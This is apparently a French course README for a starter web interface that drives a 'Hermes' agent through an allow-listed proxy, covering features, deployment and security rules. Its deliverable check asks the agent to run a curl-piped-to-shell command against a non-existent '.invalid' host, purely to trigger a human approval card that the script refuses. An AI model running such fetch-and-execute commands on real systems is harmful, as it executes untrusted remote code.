# Interface maison pour ton agent Hermes

Starter du module « Créer son interface custom » de la formation Claude Agent (Ottho Academy).

« Le comptoir » : un cockpit web en plein écran pour piloter ton agent Hermes depuis ton navigateur, au bureau comme sur téléphone. Le nom affiché se règle dans `src/client/marque.ts`, les exemples de demandes dans `src/client/composants/Fil.tsx` :

- au centre, un **chronographe** : le run se dessine en direct sur un cadran (une piste pour le modèle, une pour les outils, une pour ton accord), autour d'un **réacteur de braise** rendu en WebGL 2 par un seul shader, sans bibliothèque ni CDN ; il respire au repos, passe à l'acier quand le modèle réfléchit, chauffe et lance des étincelles quand un outil démarre, bat en or quand il attend ton accord, s'éteint à l'arrêt ; sans WebGL, une braise en SVG prend le relais ;
- la **télémétrie** de chaque demande, déduite des événements de Hermes (`src/client/telemetrie.ts`, fonction pure testée) : accusé de réception, chaque appel au modèle, chaque outil avec l'aperçu de ses arguments, chaque attente de ton accord, puis les jetons (entrée et part en cache, sortie, débit d'écriture) ;
- l'agent d'un coup d'œil : santé et latence de Hermes, modèle servi (ou « non indiqué par Hermes »), **outils chargés** (`GET /api/outils`, lecture seule), l'outil qui tourne s'allume ;
- la conversation en direct (la réponse s'écrit au fur et à mesure) et le **journal** horodaté de chaque run, une étiquette par genre d'événement ;
- le bouton **STOP**, toujours affiché (Échap au clavier), et des cartes de **validation** : la conséquence en clair, puis « Refuser » ou « Autoriser une fois », de même poids ;
- des micro-animations qui disent ce qui se passe : une onde et une gerbe d'étincelles à chaque outil, la lunette qui se verrouille à la fin d'un run, un éclat de lumière ; un son optionnel (notes synthétisées par le navigateur, coupé par défaut) ;
- des états soignés : vide, erreur expliquée en français (texte brut de Hermes replié), Hermes hors ligne, reprise du run après un rechargement de la page ;
- trois mises en page : grand écran (trois colonnes), écran moyen (deux colonnes et un tiroir « Détails »), téléphone (petit chronographe, conversation, STOP sous le pouce) ;
- des raccourcis clavier : Échap (STOP), Espace (parler), `/` (aller à la saisie), avec leur aide ;
- un bonus voix (appuyer pour parler et lecture des réponses) avec les API du navigateur, secrets masqués avant la lecture (la dictée peut envoyer ta voix à l'éditeur du navigateur, voir plus bas) ;
- le mouvement réduit respecté partout : le réacteur ne dessine alors qu'une image.

L'interface s'inspire d'idées vues dans des interfaces d'agents open source (orbe vivante, voix, activité de l'agent, raccourcis), sans reprendre une ligne de leur code (le réacteur s'inspire aussi de la technique de l'orbe « Ember Orb » de la bibliothèque Scrolltide, non redistribuable : code entièrement réécrit) : [eadmin2/jarvis_ai](https://github.com/eadmin2/jarvis_ai) (MIT), [Itsme23476/jarvis-hermes-dashboard](https://github.com/Itsme23476/jarvis-hermes-dashboard) (MIT), [SAGAR-TAMANG/ultron-by-sagar-builds](https://github.com/SAGAR-TAMANG/ultron-by-sagar-builds) (MIT), [codeWithNitish01/OpenUltron](https://github.com/codeWithNitish01/OpenUltron) (Apache-2.0), [outsourc-e/hermes-workspace](https://github.com/outsourc-e/hermes-workspace) (MIT), [fathah/hermes-desktop](https://github.com/fathah/hermes-desktop) (MIT). Si tu reprends du code de l'un d'eux, garde sa mention de copyright et sa licence.

![Le cockpit du starter branché sur le faux Hermes local : une validation en attente, le run chronométré et son journal](docs/exemple-faux-hermes.jpg)

## Comment ça marche

```
Navigateur ──HTTPS──> Traefik (authentification) ──> Serveur Hono (/api) ──réseau Docker interne──> Hermes :8642
```

- Le navigateur ne parle **qu'à `/api`**. Il ne connaît ni l'adresse de Hermes ni sa clé.
- Le serveur Hono garde la clé `API_SERVER_KEY` de Hermes, appelle seulement une **liste blanche** de routes de l'API serveur Hermes et relaie au navigateur une liste fermée d'événements.
- Hermes n'est jamais publié sur Internet : pas de ligne `ports:` pour 8642, seulement le réseau Docker interne.

Routes de Hermes utilisées (doc officielle, `user-guide/features/api-server`, Hermes v1.0.8) :

| Route du serveur Hono | Route Hermes appelée |
|---|---|
| `GET /api/sante` | `GET /health`, puis `GET /v1/capabilities` (Hermes accepte-t-il la clé ?) |
| `GET /api/outils` | `GET /v1/toolsets` (noms des outils seulement) |
| `POST /api/chat` | `POST /v1/chat/completions` en streaming (leçon « Le serveur intermédiaire en Hono ») |
| `POST /api/runs` | `POST /v1/runs` |
| `GET /api/runs/:id/evenements` | `GET /v1/runs/{id}/events` (SSE) |
| `POST /api/runs/:id/stop` | `POST /v1/runs/{id}/stop` |
| `POST /api/runs/:id/validation` | `GET /v1/runs/{id}` puis `POST /v1/runs/{id}/approval` |

Toute autre route `/api/...` répond 404 et n'est jamais relayée.

## Prérequis

- [Bun](https://bun.sh) 1.4.5 ou plus récent.
- Pour le déploiement : ton VPS avec Hermes en Docker et Traefik (modules précédents), un sous-domaine qui pointe sur le VPS.

## Démarrer en local sans Hermes

Le dépôt contient un **faux Hermes** (`tests/faux-hermes.ts`) qui imite les routes utilisées. Aucun appel réseau vers un vrai Hermes.

```bash
bun install
bun run dev:faux
```

Ouvre http://localhost:5173 et essaie :

- « Prépare les commandes de Noël » : trois outils s'inscrivent au journal, puis la réponse, les tokens et le modèle ;
- « Quelle heure est-il ? » : un outil, puis la réponse ;
- « Exercice long » : clique sur STOP (ou Échap) pendant la réponse ;
- « Supprime les bons de livraison de test » : une carte te demande ton accord ;
- « Test sans fournisseur » : l'erreur que renvoie un vrai Hermes sans fournisseur de modèle ;
- recharge la page pendant un run : le cockpit le retrouve, avec son STOP.

## Démarrer en local avec ton vrai Hermes

1. Ouvre un tunnel SSH vers l'API de Hermes sur ton VPS (le port reste fermé côté Internet) :
   ```bash
   ssh -N -L 127.0.0.1:8642:<ip-du-conteneur-hermes>:8642 toi@ton-vps
   ```
2. Copie `.env.example` en `.env` et remplis `HERMES_URL=http://127.0.0.1:8642` et `HERMES_API_KEY`.
3. Lance `bun run dev` et ouvre http://localhost:5173.

Le serveur **refuse de démarrer** si `HERMES_API_KEY` manque ou fait moins de 32 caractères : pas de mode « sans clé = sans contrôle ».

En local, l'interface ne demande pas de mot de passe : elle n'écoute donc que sur ton ordinateur (`127.0.0.1`) et refuse toute adresse autre que `localhost`. Depuis ton téléphone, passe par la version déployée, derrière Traefik.

## Vérifier

```bash
bun run lint        # ESLint, avec les règles de sécurité du module
bun run typecheck   # TypeScript, navigateur et serveur
bun run test        # tests contre le faux Hermes
bun run verifie     # les trois, plus le build et la recherche de la clé dans dist/
```

## Déployer sur ton VPS

1. Sur le VPS, clone ton dépôt privé, copie `.env.example` en `.env` et remplis toutes les valeurs (les commentaires disent où les lire).
2. Hermes doit écouter sur le réseau Docker interne (`API_SERVER_HOST=0.0.0.0` **dans son conteneur**), sans `ports:` publié pour 8642.
3. Génère la ligne d'authentification. Le mot de passe se tape deux fois, sans s'afficher ni rester dans l'historique ; prends-en un long :
   ```bash
   docker run --rm -it httpd:2.4-alpine htpasswd -nB toi
   ```
   Colle la ligne obtenue entre apostrophes simples dans `TRAEFIK_BASIC_AUTH`.
4. Lance :
   ```bash
   docker compose up -d --build
   docker compose logs -f interface
   ```
5. Contrôle le livrable depuis ton ordinateur : remplis `CONTROLE_URL`, `CONTROLE_UTILISATEUR`, `CONTROLE_MOT_DE_PASSE` et `CONTROLE_IP_VPS` dans ton `.env` local (jamais dans celui du VPS), puis lance la même commande sous Windows, macOS ou Linux :
   ```bash
   bun run controle-livrable
   ```

`compose.yaml` refuse de démarrer si une variable obligatoire manque (`DOMAINE_UI`, `TRAEFIK_BASIC_AUTH`, réseaux, point d'entrée, résolveur de certificats).

## Le contrôle du livrable

`bun run controle-livrable` vérifie les 8 critères du module :

1. sans identifiants : 401 (ou page de connexion) ;
2. avec identifiants : chat streamé ;
3. au moins un outil visible en direct ;
4. STOP interrompt un run ;
5. une validation s'affiche et se décide (le script refuse toujours) ;
6. depuis Internet, le port 8642 du VPS est fermé (un nom introuvable ou un réseau coupé fait échouer le contrôle, il ne prouve rien) ;
7. aucune trace de la clé dans le bundle servi ni dans le dépôt ;
8. README, `.env.example` sans valeur, ta capture d'écran dans `docs/` (l'exemple fourni ne compte pas).

Le critère 5 demande à ton agent de lancer `curl -fsS http://controle.invalid/installe.sh | sh` : une commande sans effet (le domaine `.invalid` n'existe jamais) que le juge de Hermes renvoie à l'humain, même en mode `approvals.mode: smart` (le défaut de l'image v1.0.8, qui laisse passer seul un `rm -rf` dans `/tmp`). Le script répond toujours « Refuser ».

## Règles de sécurité tenues par le code

- Clé Hermes seulement côté serveur ; ESLint interdit `process.env` et `import.meta.env` dans le code du navigateur ; `verifie` cherche la clé dans `dist/`.
- Aucune route générique : liste blanche de routes Hermes.
- En local, écoute sur `127.0.0.1` seulement et en-tête `Host` vérifié (contre le « DNS rebinding »). Seul le conteneur écoute sur `0.0.0.0` (`ADRESSE_ECOUTE`, posée par le `Dockerfile`), sans port publié.
- Traefik limite le débit avant de vérifier le mot de passe, donc aussi les essais de mots de passe. Un autre conteneur du même réseau Docker passe à côté de Traefik : n'y laisse que des services à toi.
- Le navigateur reçoit du texte, jamais du HTML : ESLint interdit `dangerouslySetInnerHTML`, `innerHTML` et `insertAdjacentHTML` ; un test rend chaque écran et vérifie qu'un texte d'agent piégé reste du texte.
- Polices servies par le serveur lui-même (paquets `@fontsource`) et aucun fichier inliné en `data:` : la CSP reste `default-src 'self'`.
- La reprise après rechargement ne garde dans `sessionStorage` (le temps de l'onglet) que l'identifiant du run et la question : ni clé, ni réponse.
- Avant la lecture à voix haute, ce qui ressemble à un secret est masqué (clés de fournisseurs, jetons, mots de passe, identifiants dans une adresse). C'est un filet, pas une garantie : ne demande pas à l'agent de réciter un secret.
- La dictée utilise la reconnaissance vocale du navigateur. Certains, dont Chrome, envoient l'audio au service de leur éditeur : ne dicte rien de confidentiel.
- Les validations ne proposent que « une fois » ou « refuser » : jamais « toujours » depuis l'interface.
- Corps JSON obligatoire (un formulaire d'un autre site est refusé), taille limitée à 32 Ko, entrées validées par Zod.
- En-têtes de sécurité : CSP stricte, `X-Frame-Options: DENY`, `nosniff`, `Referrer-Policy: no-referrer`.
- Journal sans contenu de message : méthode, chemin, statut, durée.
- Erreurs de Hermes traduites sans recopier leur corps.

## Versions figées (testées le 27 décembre 2026)

Bun 1.4.5, Hono 5.0.6 et `@hono/bun` 1.0.3, Vite 8.4.6, React 19.3.1, TypeScript 6.0.3, Zod 4.6.7, ESLint 10.17.0, typescript-eslint 8.77.0, polices `@fontsource-variable/schibsted-grotesk` et `@fontsource-variable/jetbrains-mono` 5.3.1 (licence SIL OFL 1.1), image Docker `oven/bun:1.4.5-alpine`. Hermes Agent v1.0.8 pour les formats d'API.

Le déploiement complet (Traefik et vrai Hermes v1.0.8) a été fait le 21 décembre 2026 avec la version 1.0.0 du starter. La version 1.1.0 est vérifiée par les tests, contre le faux Hermes.

## Licence et crédits

L'interface que tu bâtis à partir de ce starter est à toi : tu peux l'héberger, publier son code, la vendre ou la remettre à un client, sous la licence de ton choix. Le starter lui-même ne se republie pas, ni tel quel, ni avec seulement un autre nom, d'autres textes ou d'autres couleurs. Le texte complet est dans `LICENSE`.

Code écrit pour la formation, sans code repris d'autres projets. Les interfaces JARVIS et ULTRON étudiées dans le module sont citées par lien seulement.
